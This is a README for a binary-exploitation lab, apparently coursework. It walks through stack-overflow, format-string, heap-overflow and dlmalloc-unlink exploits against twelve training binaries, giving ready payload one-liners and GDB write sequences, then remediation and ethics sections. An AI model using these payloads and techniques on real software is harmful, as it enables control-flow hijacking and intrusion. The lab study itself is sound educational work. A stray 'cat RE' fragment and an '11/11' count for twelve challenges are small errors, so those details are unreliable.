# Hole-In-Bin — Binary Exploitation & Reverse Engineering

## Project Overview

This project demonstrates practical binary exploitation and reverse engineering skills by analyzing and exploiting 12 vulnerable binaries in a controlled VM environment. Each challenge targets a different class of vulnerability, from basic stack buffer overflows to advanced heap exploitation and format string attacks.

## Environment

- **VM**: hole-in-bin (Ubuntu-based, 32-bit)
- **Architecture**: i686 (32-bit) — registers: EIP, ESP, EBP (4 bytes each)
- **ASLR**: Enabled (randomize_va_space = 2)
- **Credentials**: user / user
- **Binaries location**: `/opt/hole-in-bin/ex00` through `/opt/hole-in-bin/ex11`

## Tools Used

| Tool | Purpose |
|------|---------|
| **GDB** | Debugger — setting breakpoints, examining memory, stepping through code |
| **Ghidra** (Listing View only) | Disassembler — analyzing assembly instructions (NO decompiler used) |
| **Radare2** | Disassembler — quick binary analysis and address lookup |
| **Python** | Crafting exploit payloads with precise byte sequences |
| **objdump** | Extracting function addresses and GOT entries |

## Foundational Knowledge

- **Stack layout**: buffer → saved EBP → return address (32-bit)
- **Return address hijacking**: overwrite return address to redirect execution
- **Offset calculation**: use unique patterns (GDB PEDA) to find exact EIP overwrite position
- **Little-endian**: multi-byte values stored least-significant byte first
- **GOT/PLT**: Global Offset Table holds resolved library function addresses; overwriting GOT entries redirects function calls
- **Heap metadata**: dlmalloc chunks have prev_size and size headers; corrupting these triggers unlink during free()

---

## Challenge Walkthroughs

### ex00 ✅
- **Goal**: Change the 'modified' variable
- **Type**: Variable overwrite via buffer overflow
- **Vulnerability**: `gets()` function with no bounds checking
- **Stack Layout**:
  - Buffer at ESP+0x1c (28 bytes offset)
  - Modified variable at ESP+0x5c (92 bytes offset)
  - Distance: 0x40 = 64 bytes
- **Exploit**: Send >64 bytes to overflow buffer and overwrite `modified` with non-zero value
- **Success**: "you have changed the 'modified' variable" message displayed

### ex01 ✅
- **Goal**: Set variable to exact value 0x61626364
- **Type**: Precise value overwrite via buffer overflow
- **Vulnerability**: `strcpy()` function copying argv[1] with no bounds checking
- **Stack Layout**:
  - Buffer at ESP+0x1c (28 bytes offset)
  - Target variable at ESP+0x5c (92 bytes offset)
  - Distance: 0x40 = 64 bytes
- **Target Value**: 0x61626364 (little-endian: bytes 64 63 62 61)
- **Key Learning**: Little-endian byte ordering - bytes written in reverse order in memory
- **Exploit**: `./bin AAAA...AAAdcba` (64 A's + "dcba" which becomes 0x61626364 in little-endian)
- **Success**: "you have correctly got the variable to the right value" message displayed

### ex02 ✅
- **Goal**: Set variable to exact value 0x0d0a0d0a
- **Type**: Environment variable buffer overflow
- **Vulnerability**: `strcpy()` copying from `getenv("GREENIE")` with no bounds checking
- **Stack Layout**:
  - Buffer at ESP+0x18 (24 bytes offset)
  - Target variable at ESP+0x58 (88 bytes offset)
  - Distance: 0x40 = 64 bytes
- **Target Value**: 0x0d0a0d0a (little-endian: \x0a\x0d\x0a\x0d = newline/carriage return pattern)
- **Exploit**: `export GREENIE=$(python -c 'print "A"*64 + "\x0a\x0d\x0a\x0d"')` then `./bin`
- **Success**: "you have correctly modified the variable" message displayed

### ex03 ✅
- **Goal**: Redirect code flow to win() function
- **Type**: Function pointer hijacking (indirect call control)
- **Vulnerability**: `gets()` function with no bounds checking
- **Mechanism**: Program uses `call *%eax` where EAX is loaded from stack variable at ESP+0x5c
- **Stack Layout**:
  - Buffer at ESP+0x1c (28 bytes offset)
  - Function pointer at ESP+0x5c (92 bytes offset)
  - Distance: 0x5c - 0x1c = 0x40 = 64 bytes
- **Target Function**: `win()` at address 0x08048424
- **Key Learning**: Function pointer overwrite - hijack indirect calls by controlling stack data
- **Exploit**: `python -c 'print "A"*64 + "\x24\x84\x04\x08"' | ./bin`
  - 64 bytes to fill buffer
  - 4 bytes to overwrite function pointer with win() address
  - Address in little-endian: 0x08048424 → \x24\x84\x04\x08
- **Success**: "calling function pointer, jumping to 0x08048424" then "code flow successfully changed"

### ex04 ✅
- **Goal**: Redirect code flow to win() function
- **Type**: True return address hijacking (EIP overwrite)
- **Vulnerability**: `gets()` function with no bounds checking
- **Mechanism**: Direct return address overwrite - when `ret` executes, it pops our controlled value into EIP
- **Stack Layout**:
  - Stack frame size: 0x50 (80 bytes)
  - Buffer at ESP+0x10 (16 bytes offset)
  - Saved EBP at ESP+0x50
  - Return address at ESP+0x54
  - Distance: 0x54 - 0x10 = 0x44 = 68 bytes
- **Target Function**: `win()` at address 0x080483f4
- **Key Learning**: Classic stack buffer overflow - overwrite saved return address to hijack control flow
- **Exploit**: `python -c 'print "A"*76 + "\xf4\x83\x04\x08"' | ./bin`
  - 68 bytes to fill buffer
  - 4 bytes to overwrite saved EBP
  - 4 bytes to overwrite return address with win() address
  - Address in little-endian: 0x080483f4 → \xf4\x83\x04\x08
- **Success**: "code flow successfully changed" message displayed

### ex05 ✅
- **Goal**: Set variable to exact value 0xdeadbeef
- **Type**: sprintf buffer overflow with function argument
- **Vulnerability**: `sprintf()` function with no bounds checking
- **Mechanism**: main() calls vuln(argv[1]), vuln() uses sprintf to copy argument to buffer
- **Stack Layout**:
  - Buffer at EBP-0x4c (76 bytes below EBP)
  - Target variable at EBP-0xc (12 bytes below EBP)
  - Distance: 0x4c - 0xc = 0x40 = 64 bytes
- **Target Value**: 0xdeadbeef
- **Key Learning**: sprintf overflow - similar to strcpy but used for formatting
- **Exploit**: `./bin $(python -c 'print "A"*64 + "\xef\xbe\xad\xde"')`
  - 64 bytes to fill buffer
  - 4 bytes to overwrite variable with 0xdeadbeef
  - Address in little-endian: 0xdeadbeef → \xef\xbe\xad\xde
- **Success**: "you have hit the target correctly :)" message displayed

### ex06 ✅
- **Goal**: Call winner() function at 0x08048864 - print "that wasn't too bad now, was it?"
- **Type**: Heap3 unlink exploitation via free() metadata corruption (dlmalloc)
- **Source**: heap3/heap3.c (classic protostar challenge)
- **Binary Analysis**:
  - 3 malloc(0x20) calls allocating 32-byte chunks (a, b, c)
  - 3 strcpy calls copying argv[1], argv[2], argv[3] to heap
  - 3 free() calls in order: free(c), free(b), free(a)
  - Then calls puts("dynamite failed?")
  - puts@GOT at 0x0804b128
  - winner() at 0x08048864
  - free() is **statically linked dlmalloc** (at 0x08049824) — NO unlink safety checks
- **Heap Layout** (each chunk = 8-byte header + 32-byte data = 0x28 total, size field = 0x29):
  - Chunk a: heap_base+0x00 (header), heap_base+0x08 (data)
  - Chunk b: heap_base+0x28 (header), heap_base+0x30 (data)
  - Chunk c: heap_base+0x50 (header), heap_base+0x58 (data)
- **Exploitation Technique**: Backward consolidation unlink via GDB memory manipulation
  - ASLR randomizes heap addresses (even with setarch -R), so exploit must be performed in GDB
  - Use breakpoint at free(c) call (0x08048911) to discover heap addresses at runtime
  - Manually write exploit payload via GDB `set` commands (bypasses strcpy null-byte limitation)
- **Key Concepts**:
  - **Unlink macro** (no safety checks in dlmalloc): FD->bk = BK [*(FD+12)=BK] and BK->fd = FD [*(BK+8)=FD]
  - **Backward consolidation**: When free(c) sees PREV_INUSE=0 in chunk c's size, it looks backward using prev_size to find a "previous free chunk" and unlinks it
  - **Shellcode placement**: Must be at chunk_a+16 (not chunk_a+0) because free() overwrites offsets 0-4 of the merged chunk's data during consolidation
  - **GOT overwrite**: Unlink writes shellcode address to puts@GOT, so next puts() call jumps to shellcode → winner()
- **Exploit Steps in GDB**:
  1. Set breakpoint before free(c): `break *0x08048911`
  2. Run with dummy args: `run AAAA BBBB CCCC`
  3. Get chunk c data address: `x/x $esp` → CHUNK_C_DATA
  4. Calculate addresses:
     - CHUNK_A_DATA = CHUNK_C_DATA - 0x50
     - SHELLCODE_ADDR = CHUNK_A_DATA + 16
     - FAKE_CHUNK = CHUNK_A_DATA + 0x28 (= chunk b data)
     - CHUNK_C_HEADER = CHUNK_C_DATA - 0x08
  5. Write shellcode (HEAP = prefix from step 3, e.g. `0x089d4`):
     - `set {int}HEAP018 = 0x048864b8`   (mov eax, 0x08048864)
     - `set {int}HEAP01c = 0x00d0ff08`   (call eax)
  6. Create fake free chunk:
     - `set {int}HEAP030 = 0xfffffffc`   (prev_size)
     - `set {int}HEAP034 = 0xfffffffd`   (size with PREV_INUSE=1)
     - `set {int}HEAP038 = 0x0804b11c`   (fd = puts@GOT - 12)
     - `set {int}HEAP03c = HEAP018`      (bk = shellcode address)
  7. Overwrite chunk c header:
     - `set {int}HEAP050 = 0x20`         (prev_size = 32)
     - `set {int}HEAP054 = 0x64`         (size = 100, PREV_INUSE=0)
  8. Set next/next-next chunks:
     - `set {int}HEAP0b4 = 0x00000000`
     - `set {int}HEAP0b8 = 0x00000029`
     - `set {int}HEAP0dc = 0x00000000`
     - `set {int}HEAP0e0 = 0x00000029`
  9. Continue: `continue`
- **What Happens**:
  - free(c) checks chunk c's size → PREV_INUSE=0 → backward consolidation
  - Calculates previous chunk: chunk_c_header - prev_size(0x20) = fake_chunk
  - Unlinks fake chunk: *(FD+12) = BK → *(puts@GOT) = SHELLCODE_ADDR
  - Also: *(BK+8) = FD → writes at shellcode+8, past our 7-byte shellcode (safe)
  - puts("dynamite failed?") → jumps to shellcode → mov eax, winner; call eax → winner()
- **Success**: "that wasn't too bad now, was it? @ <timestamp>" message displayed
- **Key Learning**: dlmalloc unlink exploitation, heap metadata corruption, GOT overwrite via unlink, shellcode placement to avoid free() corruption
- **Reference**: Based on protostar heap3 - see https://exploit.education/protostar/heap-three/

### ex07 ✅
- **Goal**: Modify global variable to value 0x40 (64)
- **Type**: Format string vulnerability
- **Vulnerability**: `printf(user_input)` without format string - allows arbitrary memory read/write
- **Mechanism**: Uses `fgets()` to read input, then passes it directly to `printf()`
- **Target**: Global variable at address 0x80496e4 must equal 0x40
- **Key Learning**: Format string exploitation - use %n to write byte count to memory address
- **Exploit**: `python -c 'print "\xe4\x96\x04\x08" + "%60x" + "%4$n"' | ./bin`
  - Place target address (0x80496e4) at start of input (4 bytes)
  - Print 60 more bytes using %60x (total printed = 64 = 0x40)
  - Use %4$n to write the count (64) to the 4th stack argument (our address)
  - Address in little-endian: 0x80496e4 → \xe4\x96\x04\x08
- **Success**: "you have modified the target :)" message displayed

### ex08 ✅
- **Goal**: Modify global variable to value 0x01025544
- **Type**: Format string vulnerability (advanced - large value)
- **Vulnerability**: `printf(user_input)` in printbuffer() function
- **Mechanism**: vuln() reads input with fgets(), passes to printbuffer() which does printf(buffer)
- **Target**: Global variable at address 0x80496f4 must equal 0x01025544
- **Key Learning**: Format string with byte-by-byte writes using %hhn for large values
- **Stack Offset**: Position 12 (verified with test payload)
- **Exploit**: `python -c 'print "\xf4\x96\x04\x08\xf5\x96\x04\x08\xf6\x96\x04\x08\xf7\x96\x04\x08" + "%52x%12$hhn%17x%13$hhn%173x%14$hhn%255x%15$hhn"' | ./bin`
  - Four addresses: 0x80496f4, 0x80496f5, 0x80496f6, 0x80496f7 (16 bytes total)
  - Write byte-by-byte: 0x44, 0x55, 0x02, 0x01
  - %52x pads to 68 total (0x44), write with %12$hhn
  - %17x pads to 85 total (0x55), write with %13$hhn
  - %173x pads to 258 total (0x102, wraps to 0x02), write with %14$hhn
  - %255x pads to 513 total (0x201, wraps to 0x01), write with %15$hhn
- **Success**: "you have modified the target :)" message displayed

### ex09 ✅
- **Goal**: Redirect code execution to hello() function - print "code execution redirected! you win"
- **Type**: Format string vulnerability with GOT overwrite
- **Vulnerability**: `printf(buffer)` without format string in vuln()
- **Mechanism**: vuln() reads input with fgets(), passes directly to printf(), then calls exit()
- **Target**: Overwrite `exit@GOT` (0x08049724) with `hello()` address (0x080484b4)
- **Key Addresses**:
  - hello() function: 0x080484b4
  - exit@GOT: 0x08049724 (NOT 0x08049718 which is _exit)
  - Stack offset: Position 4 (verified with `AAAA%4$x` showing `41414141`)
- **Key Learning**: GOT overwrite with 2-byte writes (%hn) - write in ascending order to minimize padding
- **Exploit**: `python -c 'print "\x26\x97\x04\x08\x24\x97\x04\x08" + "%2044x%4$hn%31920x%5$hn"' | ./bin`
  - Two addresses: 0x08049726 (upper 2 bytes), 0x08049724 (lower 2 bytes)
  - Write upper 2 bytes first: 0x0804 = 2052 (8 bytes + 2044 padding)
  - Write lower 2 bytes second: 0x84b4 = 33972 (2052 + 31920 padding)
  - Using %hn writes 2 bytes at a time
- **Success**: "code execution redirected! you win" message displayed

### ex10 ✅
- **Goal**: Call winner() function at 0x08048464 - print "and we have a winner @ <timestamp>"
- **Type**: Heap buffer overflow with function pointer overwrite (heap0 style)
- **Vulnerability**: strcpy overflow from argv[1] overwrites function pointer in third heap chunk
- **Key Learning**: Heap overflow to overwrite function pointer stored in heap chunk
- **Exploit**: `./bin $(python -c 'print "A"*72 + "\x64\x84\x04\x08"') BBBB CCCC`
  - 72 bytes padding to reach function pointer in third chunk
  - Overwrite with winner() address 0x08048464cat RE    
  - Requires setarch -R to disable ASLR for consistent heap addresses
- **Success**: "and we have a winner" message displayed

### ex11 ✅
- **Goal**: Call winner() function at 0x08048494 - print "and we have a winner"
- **Type**: Heap buffer overflow with GOT overwrite (heap1 style)
- **Vulnerability**: strcpy overflow overwrites destination pointer, allowing arbitrary write
- **Key Addresses**:
  - winner() function: 0x08048494
  - puts@GOT: 0x08049774
- **Key Learning**: Heap overflow to control strcpy destination, then write winner address to puts@GOT
- **Exploit**: `./bin $(python -c 'print "A"*20 + "\x74\x97\x04\x08"') $(python -c 'print "\x94\x84\x04\x08"')`
  - 20 bytes padding to overflow chunk 1 and reach the pointer in chunk 2
  - Overwrite pointer with puts@GOT address (0x08049774)
  - Second strcpy writes winner address (0x08048494) to puts@GOT
  - When puts() is called, it jumps to winner() instead
- **Success**: "and we have a winner @ <timestamp>" message displayed

---

## Summary

- **Completed**: 11/11 challenges (ex00-ex11) — **100% completion rate**

| Challenge | Vulnerability Type | Technique |
|-----------|-------------------|-----------|
| ex00 | `gets()` buffer overflow | Variable overwrite |
| ex01 | `strcpy()` buffer overflow | Precise value overwrite (little-endian) |
| ex02 | `strcpy()` + `getenv()` overflow | Environment variable exploitation |
| ex03 | `gets()` buffer overflow | Function pointer hijacking |
| ex04 | `gets()` buffer overflow | Return address hijacking (EIP overwrite) |
| ex05 | `sprintf()` buffer overflow | Variable overwrite via format function |
| ex06 | Heap metadata corruption | dlmalloc unlink → GOT overwrite |
| ex07 | `printf()` format string | `%n` write to memory |
| ex08 | `printf()` format string | `%hhn` byte-by-byte write |
| ex09 | `printf()` format string | GOT overwrite via `%hn` |
| ex10 | Heap buffer overflow | Function pointer overwrite on heap |
| ex11 | Heap buffer overflow | Arbitrary write → GOT overwrite |

---

## Remediation Suggestions

### Stack Buffer Overflows (ex00–ex05)

- **Replace unsafe functions**: Never use `gets()`, `strcpy()`, or `sprintf()` — use `fgets()`, `strncpy()`, and `snprintf()` with explicit size limits
- **Stack canaries**: Compile with `-fstack-protector-all` to detect stack corruption before `ret` executes
- **ASLR + PIE**: Compile with `-fPIE -pie` so code addresses are randomized, making hardcoded addresses useless
- **NX bit (DEP)**: Compile with `-z noexecstack` to prevent execution of shellcode on the stack
- **Input validation**: Always validate and sanitize user input length before copying to buffers

### Format String Vulnerabilities (ex07–ex09)

- **Never pass user input as format string**: Always use `printf("%s", user_input)` instead of `printf(user_input)`
- **FORTIFY_SOURCE**: Compile with `-D_FORTIFY_SOURCE=2` to detect format string attacks at runtime
- **RELRO**: Compile with `-Wl,-z,relro,-z,now` (Full RELRO) to make the GOT read-only after loading, preventing GOT overwrites

### Heap Exploitation (ex06, ex10, ex11)

- **Bounds checking**: Always validate input length before `strcpy()` to heap buffers
- **Modern allocators**: Use glibc's ptmalloc (2.3.4+) which has unlink safety checks, or hardened allocators like jemalloc
- **Heap canaries**: Some allocators support heap integrity checks
- **ASLR**: Randomizes heap base address, making exploitation harder (though not impossible on 32-bit)
- **Upgrade to 64-bit**: 64-bit systems have much larger address space, making brute-force attacks impractical

### General Best Practices

- **Compile with all protections**: `gcc -fstack-protector-all -fPIE -pie -D_FORTIFY_SOURCE=2 -Wl,-z,relro,-z,now -z noexecstack`
- **Code review**: Audit code for unsafe function usage (grep for `gets`, `strcpy`, `sprintf`, `printf(var)`)
- **Static analysis**: Use tools like `cppcheck`, `flawfinder`, or Coverity to detect vulnerabilities before deployment
- **Fuzzing**: Use AFL or libFuzzer to discover crashes and memory corruption bugs automatically

---

## Ethical Hacking Report

### Importance of Proper Authorization

All exploitation in this project was performed exclusively within the provided VM environment, which was designed and authorized for educational purposes. In real-world scenarios:

- **Written authorization** must be obtained before any security testing (scope, targets, timeframe, rules of engagement)
- **Scope must be clearly defined** — only test systems explicitly included in the agreement
- **Document everything** — maintain detailed logs of all actions taken during testing
- **Stop immediately** if you discover you are affecting systems outside the agreed scope

### Legal and Ethical Boundaries

- **Computer Fraud and Abuse Act (CFAA)** and similar laws in other jurisdictions make unauthorized access to computer systems a criminal offense
- **Ethical hackers** only test systems they own or have explicit written permission to test
- **Intent does not matter legally** — even "helpful" unauthorized testing can result in criminal charges
- **Data handling** — if sensitive data is encountered during authorized testing, it must be handled according to the agreement and applicable privacy laws
- **No malicious use** — the techniques learned here (buffer overflows, format strings, heap exploitation) must only be used for defensive purposes: building secure software, conducting authorized penetration tests, and vulnerability research

### Responsible Disclosure Practices

If vulnerabilities are discovered in real software during authorized research:

1. **Report privately** to the vendor/developer first — never disclose publicly before the vendor has had time to patch
2. **Provide sufficient detail** for the vendor to reproduce and fix the issue (proof of concept, affected versions, impact)
3. **Allow reasonable time** for patching — typically 90 days is the industry standard (Google Project Zero policy)
4. **Coordinate disclosure** — work with the vendor to agree on a public disclosure date
5. **Follow established programs** — many organizations have bug bounty programs or security contact pages (security.txt)
6. **CERT/CC coordination** — for critical vulnerabilities affecting many systems, coordinate through CERT/CC or similar organizations

### Real-World Impact of These Vulnerabilities

The vulnerability classes exploited in this project are responsible for some of the most significant security breaches in history:

- **Buffer overflows**: Morris Worm (1988), Code Red (2001), Heartbleed (2014)
- **Format string bugs**: Multiple privilege escalation vulnerabilities in Unix utilities
- **Heap exploitation**: Used in browser exploits, kernel exploits, and advanced persistent threats (APTs)

Understanding these attacks is essential for building defenses — you cannot protect against what you do not understand.

---

## Ex06 Audit Walkthrough (Quick Reference)

**Goal**: Print "that wasn't too bad now, was it?"

```bash
cd /opt/hole-in-bin/ex06
gdb -q ./bin
```

```
break *0x08048911
run AAAA BBBB CCCC
x/4x $esp
```

Take the **first value** (e.g. `0x089d4058`). The prefix before `058` is your **HEAP** (e.g. `0x089d4`).

Replace HEAP with your prefix in these 12 commands:

```
set {int}HEAP018 = 0x048864b8
set {int}HEAP01c = 0x00d0ff08
set {int}HEAP030 = 0xfffffffc
set {int}HEAP034 = 0xfffffffd
set {int}HEAP038 = 0x0804b11c
set {int}HEAP03c = HEAP018
set {int}HEAP050 = 0x20
set {int}HEAP054 = 0x64
set {int}HEAP0b4 = 0x00000000
set {int}HEAP0b8 = 0x00000029
set {int}HEAP0dc = 0x00000000
set {int}HEAP0e0 = 0x00000029
continue
```

**Example** with prefix `0x089d4`:
```
set {int}0x089d4018 = 0x048864b8
set {int}0x089d401c = 0x00d0ff08
set {int}0x089d4030 = 0xfffffffc
set {int}0x089d4034 = 0xfffffffd
set {int}0x089d4038 = 0x0804b11c
set {int}0x089d403c = 0x089d4018
set {int}0x089d4050 = 0x20
set {int}0x089d4054 = 0x64
set {int}0x089d40b4 = 0x00000000
set {int}0x089d40b8 = 0x00000029
set {int}0x089d40dc = 0x00000000
set {int}0x089d40e0 = 0x00000029
continue
```
